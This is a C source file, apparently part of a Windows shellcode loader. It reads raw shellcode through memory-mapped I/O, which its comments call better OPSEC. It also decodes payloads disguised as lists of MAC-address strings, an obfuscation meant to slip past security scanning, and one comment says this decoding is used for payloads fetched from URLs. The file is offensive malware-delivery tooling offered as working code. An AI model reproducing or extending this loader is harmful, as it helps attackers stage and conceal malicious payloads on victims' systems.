/*
 * file_operations.c - File I/O implementation
 */

#include "../include/file_ops.h"
#include "../include/utils.h"
#include <math.h>

LOADER_ERROR ReadShellcodeFromFile(
    const char* filename,
    PSHELLCODE_CONTEXT ctx
) {
    SIZE_T fileSize = 0;
    
    if (!filename || !ctx) {
        return LOADER_ERROR_INVALID_PARAMETER;
    }
    
    // Validate file
    if (!ValidateShellcodeFile(filename, &fileSize)) {
        return LOADER_ERROR_FILE_NOT_FOUND;
    }
    
    printf("[*] Reading shellcode from: %s\n", filename);
    
    // Use memory-mapped I/O for better OPSEC
    return ReadShellcode_MemoryMapped(filename, &ctx->buffer, &ctx->size);
}

LOADER_ERROR ReadShellcode_MemoryMapped(
    const char* filename,
    unsigned char** buffer,
    SIZE_T* size
) {
    HANDLE hFile = INVALID_HANDLE_VALUE;
    HANDLE hMapping = NULL;
    LPVOID pView = NULL;
    DWORD fileSize = 0;
    unsigned char* localBuffer = NULL;
    LOADER_ERROR result = LOADER_SUCCESS;
    
    PrintInfo("File loading method: Memory-mapped I/O");
    
    // Open file
    hFile = CreateFileA(
        filename,
        GENERIC_READ,
        FILE_SHARE_READ,
        NULL,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        NULL
    );
    
    if (hFile == INVALID_HANDLE_VALUE) {
        PrintError("CreateFileA", GetLastError());
        return LOADER_ERROR_FILE_NOT_FOUND;
    }
    
    fileSize = GetFileSize(hFile, NULL);
    printf("[+] File size: %lu bytes\n", fileSize);
    
    // Create file mapping
    hMapping = CreateFileMappingA(
        hFile,
        NULL,
        PAGE_READONLY,
        0,
        0,
        NULL
    );
    
    if (!hMapping) {
        PrintError("CreateFileMappingA", GetLastError());
        CloseHandle(hFile);
        return LOADER_ERROR_ALLOCATION_FAILED;
    }
    
    // Map view
    pView = MapViewOfFile(
        hMapping,
        FILE_MAP_READ,
        0,
        0,
        0
    );
    
    if (!pView) {
        PrintError("MapViewOfFile", GetLastError());
        CloseHandle(hMapping);
        CloseHandle(hFile);
        return LOADER_ERROR_ALLOCATION_FAILED;
    }
    
    printf("[+] File mapped to memory: 0x%p\n", pView);
    
    // Allocate our own buffer
    localBuffer = (unsigned char*)malloc(fileSize);
    if (!localBuffer) {
        PrintError("malloc", 0);
        result = LOADER_ERROR_ALLOCATION_FAILED;
        goto cleanup;
    }
    
    // Copy data
    memcpy(localBuffer, pView, fileSize);
    PrintSuccess("Shellcode copied to buffer");
    
    *buffer = localBuffer;
    *size = (SIZE_T)fileSize;
    
cleanup:
    if (pView) UnmapViewOfFile(pView);
    if (hMapping) CloseHandle(hMapping);
    if (hFile != INVALID_HANDLE_VALUE) CloseHandle(hFile);
    
    return result;
}

BOOL ValidateShellcodeFile(const char* filename, SIZE_T* fileSize) {
    HANDLE hFile;
    DWORD size;
    
    hFile = CreateFileA(
        filename,
        GENERIC_READ,
        FILE_SHARE_READ,
        NULL,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        NULL
    );
    
    if (hFile == INVALID_HANDLE_VALUE) {
        printf("[-] File not found: %s\n", filename);
        return FALSE;
    }
    
    size = GetFileSize(hFile, NULL);
    CloseHandle(hFile);
    
    if (size == 0 || size == INVALID_FILE_SIZE) {
        printf("[-] Invalid file size\n");
        return FALSE;
    }
    
    if (size > MAX_SHELLCODE_SIZE) {
        printf("[-] File too large: %lu bytes (max: %lu)\n", 
               size, MAX_SHELLCODE_SIZE);
        return FALSE;
    }
    
    if (fileSize) {
        *fileSize = (SIZE_T)size;
    }
    
    return TRUE;
}

void DisplayShellcodeInfo(const unsigned char* buffer, SIZE_T size) {
    double entropy;
    
    printf("\n[*] Shellcode Analysis:\n");
    
    // Display first 32 bytes
    printf("    First 32 bytes (hex):\n    ");
    HexDump(buffer, size, 32);
    
    // Calculate entropy
    entropy = CalculateEntropy(buffer, size);
    printf("    Entropy: %.2f bits/byte\n", entropy);
    
    if (entropy > 7.5) {
        printf("    [!] High entropy - likely encrypted/packed\n");
    } else if (entropy < 3.0) {
        printf("    [!] Low entropy - unusual for shellcode\n");
    }
    
    // Check for common patterns
    BOOL hasNOPs = FALSE;
    BOOL hasINT3 = FALSE;
    
    for (SIZE_T i = 0; i < min(size, 100); i++) {
        if (buffer[i] == 0x90) hasNOPs = TRUE;
        if (buffer[i] == 0xCC) hasINT3 = TRUE;
    }
    
    printf("    Contains NOP sled: %s\n", hasNOPs ? "Yes" : "No");
    printf("    Contains INT3: %s\n", hasINT3 ? "Yes (debugger breakpoint)" : "No");
}

double CalculateEntropy(const unsigned char* buffer, SIZE_T size) {
    int freq[256] = {0};
    double entropy = 0.0;

    // Count byte frequencies
    for (SIZE_T i = 0; i < size; i++) {
        freq[buffer[i]]++;
    }

    // Calculate Shannon entropy
    for (int i = 0; i < 256; i++) {
        if (freq[i] > 0) {
            double p = (double)freq[i] / size;
            entropy -= p * log2(p);
        }
    }

    return entropy;
}


// Parse MAC address string to 6 bytes
static BOOL ParseMACAddress(const char* macStr, unsigned char* bytes) {
    int values[6];
    int count;

    // Try colon separator
    count = sscanf_s(macStr, "%02X:%02X:%02X:%02X:%02X:%02X",
                     &values[0], &values[1], &values[2],
                     &values[3], &values[4], &values[5]);

    // Try dash separator if colon failed
    if (count != 6) {
        count = sscanf_s(macStr, "%02X-%02X-%02X-%02X-%02X-%02X",
                         &values[0], &values[1], &values[2],
                         &values[3], &values[4], &values[5]);
    }

    if (count != 6) {
        return FALSE;
    }

    // Convert to bytes
    for (int i = 0; i < 6; i++) {
        bytes[i] = (unsigned char)values[i];
    }

    return TRUE;
}

// Deobfuscate MAC addresses from buffer (for URL downloads)
LOADER_ERROR DeobfuscateMACAddresses(
    const unsigned char* macData,
    SIZE_T macDataSize,
    unsigned char** shellcode,
    SIZE_T* shellcodeSize
) {
    unsigned char* buffer = NULL;
    SIZE_T bufferSize = 0;
    SIZE_T bytesDecoded = 0;

    if (!macData || !shellcode || !shellcodeSize || macDataSize == 0) {
        return LOADER_ERROR_INVALID_PARAMETER;
    }

    PrintInfo("Deobfuscating MAC addresses from downloaded data");

    // Make a null-terminated copy
    char* fileContent = (char*)malloc(macDataSize + 1);
    if (!fileContent) {
        return LOADER_ERROR_ALLOCATION_FAILED;
    }

    memcpy(fileContent, macData, macDataSize);
    fileContent[macDataSize] = '\0';

    // Count MAC addresses (count newlines)
    int macCount = 0;
    for (SIZE_T i = 0; i < macDataSize; i++) {
        if (fileContent[i] == '\n') {
            macCount++;
        }
    }

    // Add one more if data doesn't end with newline
    if (macDataSize > 0 && fileContent[macDataSize - 1] != '\n') {
        macCount++;
    }

    printf("[*] Found %d MAC addresses\n", macCount);

    if (macCount == 0) {
        free(fileContent);
        return LOADER_ERROR_INVALID_PARAMETER;
    }

    // Allocate buffer for decoded data (6 bytes per MAC)
    bufferSize = macCount * 6;
    buffer = (unsigned char*)malloc(bufferSize);
    if (!buffer) {
        free(fileContent);
        return LOADER_ERROR_ALLOCATION_FAILED;
    }

    printf("[*] Allocated %zu bytes for decoded payload\n", bufferSize);

    // Parse MAC addresses line by line
    char* linePtr = fileContent;
    char* nextLine;
    int macIndex = 0;

    while (linePtr && *linePtr && macIndex < macCount) {
        // Find end of line
        nextLine = strchr(linePtr, '\n');
        if (nextLine) {
            *nextLine = '\0';
            nextLine++;
        }

        // Remove carriage return if present
        char* cr = strchr(linePtr, '\r');
        if (cr) {
            *cr = '\0';
        }

        // Skip empty lines
        if (strlen(linePtr) == 0) {
            linePtr = nextLine;
            continue;
        }

        // Parse MAC address
        unsigned char macBytes[6];
        if (ParseMACAddress(linePtr, macBytes)) {
            memcpy(buffer + (macIndex * 6), macBytes, 6);
            macIndex++;
            bytesDecoded += 6;
        } else {
            printf("[!] Warning: Invalid MAC address: %s\n", linePtr);
        }

        linePtr = nextLine;
    }

    free(fileContent);

    if (bytesDecoded == 0) {
        free(buffer);
        printf("[-] No valid MAC addresses decoded\n");
        return LOADER_ERROR_INVALID_PARAMETER;
    }

    printf("[+] Decoded %zu bytes from %d MAC addresses\n", bytesDecoded, macIndex);

    // Remove padding (trailing null bytes)
    while (bytesDecoded > 0 && buffer[bytesDecoded - 1] == 0x00) {
        bytesDecoded--;
    }

    printf("[*] Payload size after removing padding: %zu bytes\n", bytesDecoded);
    PrintSuccess("MAC address deobfuscation complete");

    *shellcode = buffer;
    *shellcodeSize = bytesDecoded;

    return LOADER_SUCCESS;
}

// Read and deobfuscate shellcode from MAC address file
LOADER_ERROR ReadShellcodeFromMACFile(
    const char* filename,
    PSHELLCODE_CONTEXT ctx
) {
    HANDLE hFile = INVALID_HANDLE_VALUE;
    unsigned char* buffer = NULL;
    SIZE_T bufferSize = 0;
    SIZE_T bytesDecoded = 0;
    char line[256];
    DWORD bytesRead;
    LOADER_ERROR result = LOADER_SUCCESS;

    if (!filename || !ctx) {
        return LOADER_ERROR_INVALID_PARAMETER;
    }

    printf("[*] Reading MAC addresses from: %s\n", filename);
    PrintInfo("Obfuscation method: MAC Address Encoding");

    // Open file
    hFile = CreateFileA(filename, GENERIC_READ, FILE_SHARE_READ, NULL,
                        OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);

    if (hFile == INVALID_HANDLE_VALUE) {
        PrintError("CreateFileA", GetLastError());
        return LOADER_ERROR_FILE_NOT_FOUND;
    }

    // Get file size
    DWORD fileSize = GetFileSize(hFile, NULL);
    if (fileSize == INVALID_FILE_SIZE || fileSize == 0) {
        CloseHandle(hFile);
        return LOADER_ERROR_FILE_NOT_FOUND;
    }

    printf("[+] MAC file size: %lu bytes\n", fileSize);

    // Read entire file
    char* fileContent = (char*)malloc(fileSize + 1);
    if (!fileContent) {
        CloseHandle(hFile);
        return LOADER_ERROR_ALLOCATION_FAILED;
    }

    if (!ReadFile(hFile, fileContent, fileSize, &bytesRead, NULL)) {
        free(fileContent);
        CloseHandle(hFile);
        return LOADER_ERROR_FILE_NOT_FOUND;
    }
    fileContent[bytesRead] = '\0';
    CloseHandle(hFile);

    // Count MAC addresses (count newlines)
    int macCount = 0;
    for (DWORD i = 0; i < bytesRead; i++) {
        if (fileContent[i] == '\n') {
            macCount++;
        }
    }

    // Add one more if file doesn't end with newline
    if (bytesRead > 0 && fileContent[bytesRead - 1] != '\n') {
        macCount++;
    }

    printf("[*] Found %d MAC addresses\n", macCount);

    if (macCount == 0) {
        free(fileContent);
        return LOADER_ERROR_INVALID_PARAMETER;
    }

    // Allocate buffer for decoded data (6 bytes per MAC)
    bufferSize = macCount * 6;
    buffer = (unsigned char*)malloc(bufferSize);
    if (!buffer) {
        free(fileContent);
        return LOADER_ERROR_ALLOCATION_FAILED;
    }

    printf("[*] Allocated %zu bytes for decoded payload\n", bufferSize);

    // Parse MAC addresses line by line
    char* linePtr = fileContent;
    char* nextLine;
    int macIndex = 0;

    while (linePtr && *linePtr && macIndex < macCount) {
        // Find end of line
        nextLine = strchr(linePtr, '\n');
        if (nextLine) {
            *nextLine = '\0';
            nextLine++;
        }

        // Remove carriage return if present
        char* cr = strchr(linePtr, '\r');
        if (cr) {
            *cr = '\0';
        }

        // Skip empty lines
        if (strlen(linePtr) == 0) {
            linePtr = nextLine;
            continue;
        }

        // Parse MAC address
        unsigned char macBytes[6];
        if (ParseMACAddress(linePtr, macBytes)) {
            memcpy(buffer + (macIndex * 6), macBytes, 6);
            macIndex++;
            bytesDecoded += 6;
        } else {
            printf("[!] Warning: Invalid MAC address: %s\n", linePtr);
        }

        linePtr = nextLine;
    }

    free(fileContent);

    if (bytesDecoded == 0) {
        free(buffer);
        printf("[-] No valid MAC addresses decoded\n");
        return LOADER_ERROR_INVALID_PARAMETER;
    }

    printf("[+] Decoded %zu bytes from %d MAC addresses\n", bytesDecoded, macIndex);
    PrintSuccess("MAC address deobfuscation complete");

    // Remove padding (trailing null bytes)
    while (bytesDecoded > 0 && buffer[bytesDecoded - 1] == 0x00) {
        bytesDecoded--;
    }

    printf("[*] Payload size after removing padding: %zu bytes\n", bytesDecoded);

    ctx->buffer = buffer;
    ctx->size = bytesDecoded;
    ctx->isAllocated = TRUE;

    return result;
}

